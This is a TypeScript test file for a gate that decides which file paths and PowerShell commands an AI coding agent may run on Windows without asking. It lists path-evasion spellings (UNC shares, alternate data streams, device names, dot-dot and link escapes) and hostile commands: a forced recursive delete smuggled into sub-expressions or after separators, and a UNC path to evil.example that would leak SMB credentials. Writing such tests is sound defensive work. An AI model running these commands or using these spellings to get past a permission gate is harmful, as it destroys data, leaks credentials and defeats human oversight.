/**
 * @vitest-environment node
 *
 * The agy → ladder adapter on Windows path forms (ADR-126): which spellings count as "exact" (the
 * ones the artifact folder's allowance and the `Cwd` check trust), and which are asked about. On
 * an in-memory win32 filesystem, so every host runs them.
 */
import { describe, expect, it, vi } from 'vitest'

vi.mock('../../services/logger', () => ({
  logger: { debug: vi.fn(), info: vi.fn(), warn: vi.fn(), error: vi.fn(), isEnabled: () => false }
}))

import { makeVirtualFs } from '../../../test/helpers/virtual-path-fs'
import { evaluateAgyCall } from '../agy-ladder-adapter'
import { decideAgyPreTool } from '../agy-gate-verdict'
import { gateCtx, hookPayload, OTHER, ROOT, type GateTree } from './agy-gate-fixture'

const BASE = 'C:\\t'
const WS = `${BASE}\\ws`
const OUTSIDE = `${BASE}\\outside`
const GEM = `${BASE}\\gem`
const BRAIN = `${GEM}\\antigravity-cli\\brain\\${ROOT}`

const fs = makeVirtualFs('win32', {
  [BASE]: 'dir',
  [WS]: 'dir',
  [`${WS}\\src`]: 'dir',
  [`${WS}\\notes.txt`]: 'file',
  [OUTSIDE]: 'dir',
  [GEM]: 'dir',
  [`${GEM}\\antigravity-cli`]: 'dir',
  [`${GEM}\\antigravity-cli\\brain`]: 'dir',
  [BRAIN]: 'dir',
  [`${BRAIN}\\plan.md`]: 'file',
  [`${BRAIN}\\.system_generated`]: 'dir',
  [`${BRAIN}\\escape`]: { link: OUTSIDE },
  [`${GEM}\\antigravity-cli\\brain\\${OTHER}`]: 'dir'
})

const tree = {
  base: BASE,
  ws: WS,
  outside: OUTSIDE,
  gem: GEM,
  gemReal: GEM,
  hookDir: `${BASE}\\hook`,
  brain: BRAIN,
  cleanup: () => {}
} satisfies GateTree

const ctx = (mode = 'default') =>
  gateCtx(tree, {
    mode,
    platform: 'win32',
    fs,
    homeDir: 'C:\\Users\\u',
    gateFiles: [`${GEM}\\config\\hooks.json`, `${BASE}\\hook`]
  })

const gate = (name: string, args: Record<string, unknown>, mode = 'default') =>
  decideAgyPreTool(hookPayload(tree, name, args, { artifactDir: BRAIN }), ctx(mode))

const sources = (args: Record<string, unknown>): string[] =>
  evaluateAgyCall(
    {
      name: 'run_command',
      args,
      conversationId: ROOT,
      rootConversationId: ROOT,
      artifactDirectoryPath: BRAIN
    },
    ctx()
  ).verdicts.map((v) => v.source)

describe('a Windows path is exact when it is a drive path in its own backslash spelling', () => {
  it.each([
    ['as spelled', `${WS}\\notes.txt`],
    ['with a lower-case drive letter', `c:\\t\\ws\\notes.txt`],
    ['in another case (the volume folds it)', `C:\\T\\WS\\NOTES.TXT`]
  ])('reads a workspace file %s without a card', (_label, file) => {
    expect(gate('read_file', { Path: file })).toMatchObject({ decision: 'auto_approve' })
  })

  it('takes a trailing backslash on a folder', () => {
    expect(gate('list_dir', { DirectoryPath: `${WS}\\src\\` }).decision).toBe('auto_approve')
  })

  it.each([
    ['a forward slash', `C:/t/ws/notes.txt`],
    ['a dot segment', `${WS}\\.\\notes.txt`],
    ['a dot-dot segment', `${WS}\\src\\..\\notes.txt`],
    ['a doubled separator', `${WS}\\\\notes.txt`],
    ['no drive (rooted)', `\\t\\ws\\notes.txt`],
    ['a relative path', `ws\\notes.txt`],
    ['a drive-relative path', `C:notes.txt`],
    ['a home path', `~\\notes.txt`],
    ['an @ prefix', `@${WS}\\notes.txt`],
    ['a no-break space', `${WS}\\no\u00A0tes.txt`],
    ['the extended-length namespace', `\\\\?\\${WS}\\notes.txt`],
    ['a UNC share', `\\\\server\\share\\notes.txt`],
    ['a trailing dot', `${WS}\\notes.txt.`],
    ['a trailing space', `${WS}\\notes.txt `],
    ['an alternate data stream', `${WS}\\notes.txt::$DATA`],
    ['a DOS device name', `${WS}\\NUL`],
    ['a DOS device name with an extension', `${WS}\\con.txt`]
  ])('asks about %s, and never auto-approves it', (_label, file) => {
    for (const mode of ['default', 'acceptEdits', 'auto']) {
      const answer = gate('read_file', { Path: file }, mode)
      expect(answer.decision, `${mode}: ${file}`).not.toBe('auto_approve')
      expect(answer.decision, `${mode}: ${file}`).not.toBe('allow')
    }
  })

  it('asks about a spelling pi would rewrite as inexact, naming the field', () => {
    for (const file of [`C:/t/ws/notes.txt`, `${WS}\\src\\..\\notes.txt`]) {
      expect(
        evaluateAgyCall(
          {
            name: 'read_file',
            args: { Path: file },
            conversationId: ROOT,
            rootConversationId: ROOT
          },
          ctx()
        ).verdicts.map((v) => v.source)
      ).toContain('agy-exact-field')
    }
  })
})

describe("agy's artifact folder on Windows", () => {
  const write = (file: string, mode = 'plan') => gate('write_file', { Path: file }, mode)

  it('lets agy write its plan in plan mode, in any spelling of the folder that is exact', () => {
    expect(write(`${BRAIN}\\plan.md`)).toMatchObject({ decision: 'auto_approve' })
    expect(write(`${BRAIN}\\new.md`)).toMatchObject({ decision: 'auto_approve' })
    expect(write(`c:\\T\\GEM\\antigravity-cli\\BRAIN\\${ROOT}\\new.md`).decision).toBe(
      'auto_approve'
    )
  })

  it.each([
    ['a forward slash', `${BRAIN}\\plan.md`.replaceAll('\\', '/')],
    ['a dot-dot into another conversation', `${BRAIN}\\..\\${OTHER}\\x.md`],
    ['another conversation', `${GEM}\\antigravity-cli\\brain\\${OTHER}\\x.md`],
    ['agy’s logs', `${BRAIN}\\.system_generated\\logs\\x.jsonl`],
    ['agy’s logs in another case', `${BRAIN}\\.SYSTEM_GENERATED\\x.jsonl`],
    ['agy’s logs with a trailing dot', `${BRAIN}\\.system_generated.\\x.jsonl`],
    ['an alternate data stream', `${BRAIN}\\plan.md::$DATA`],
    ['the extended-length namespace', `\\\\?\\${BRAIN}\\plan.md`],
    ['a link out of the folder', `${BRAIN}\\escape\\x.md`],
    ['a DOS device name', `${BRAIN}\\NUL`],
    ['the folder of the data root', `${GEM}\\antigravity-cli\\x.md`]
  ])('takes no allowance for %s', (_label, file) => {
    expect(write(file, 'plan').decision).toBe('deny')
    expect(write(file, 'default').decision).toBe('force_ask')
    expect(write(file, 'auto').decision).toBe('force_ask')
  })

  it('takes no allowance when the payload reports another folder', () => {
    const answer = decideAgyPreTool(
      hookPayload(
        tree,
        'write_file',
        { Path: `${BRAIN}\\plan.md` },
        { artifactDir: `${GEM}\\antigravity-cli\\brain\\${OTHER}` }
      ),
      ctx('plan')
    )
    expect(answer.decision).toBe('deny')
  })
})

describe('a run_command Cwd on Windows', () => {
  it('inside the workspace in its exact spelling is a plain command', () => {
    expect(sources({ CommandLine: 'dir', Cwd: `${WS}\\src` })).not.toContain('agy-cwd')
  })

  it.each([
    ['outside the workspace', OUTSIDE],
    ['a forward-slash spelling', `C:/t/ws/src`],
    ['a dot-dot spelling', `${WS}\\src\\..\\..\\outside`],
    ['a UNC share', `\\\\server\\share`],
    ['the extended-length namespace', `\\\\?\\${WS}\\src`]
  ])('%s is asked about', (_label, cwd) => {
    expect(sources({ CommandLine: 'dir', Cwd: cwd })).toContain('agy-cwd')
  })
})

describe("plan mode's bash gate on Windows: PowerShell, so the read-only checker alone decides", () => {
  const plan = (CommandLine: string) => gate('run_command', { CommandLine }, 'plan')

  it.each([
    ['a parenthesised sub-expression', 'echo (Remove-Item -Recurse -Force victim)'],
    ['an array sub-expression', 'echo @(Remove-Item -Recurse -Force victim)'],
    ['a bare CR between statements', 'ls\rRemove-Item -Recurse -Force victim'],
    ['the pwsh 7 background operator', 'ls & Remove-Item -Recurse -Force victim'],
    ['a UNC path (SMB credential leak)', 'ls \\\\evil.example\\share']
  ])('does not auto-approve %s', (_label, command) => {
    const answer = plan(command)
    expect(answer.decision, command).not.toBe('auto_approve')
    expect(answer.decision, command).not.toBe('allow')
  })

  it.each(['ls', 'Get-Content notes.txt', 'cat notes.txt'])(
    'still auto-approves %s in the workspace',
    (command) => {
      expect(plan(command)).toMatchObject({ decision: 'auto_approve' })
    }
  )
})
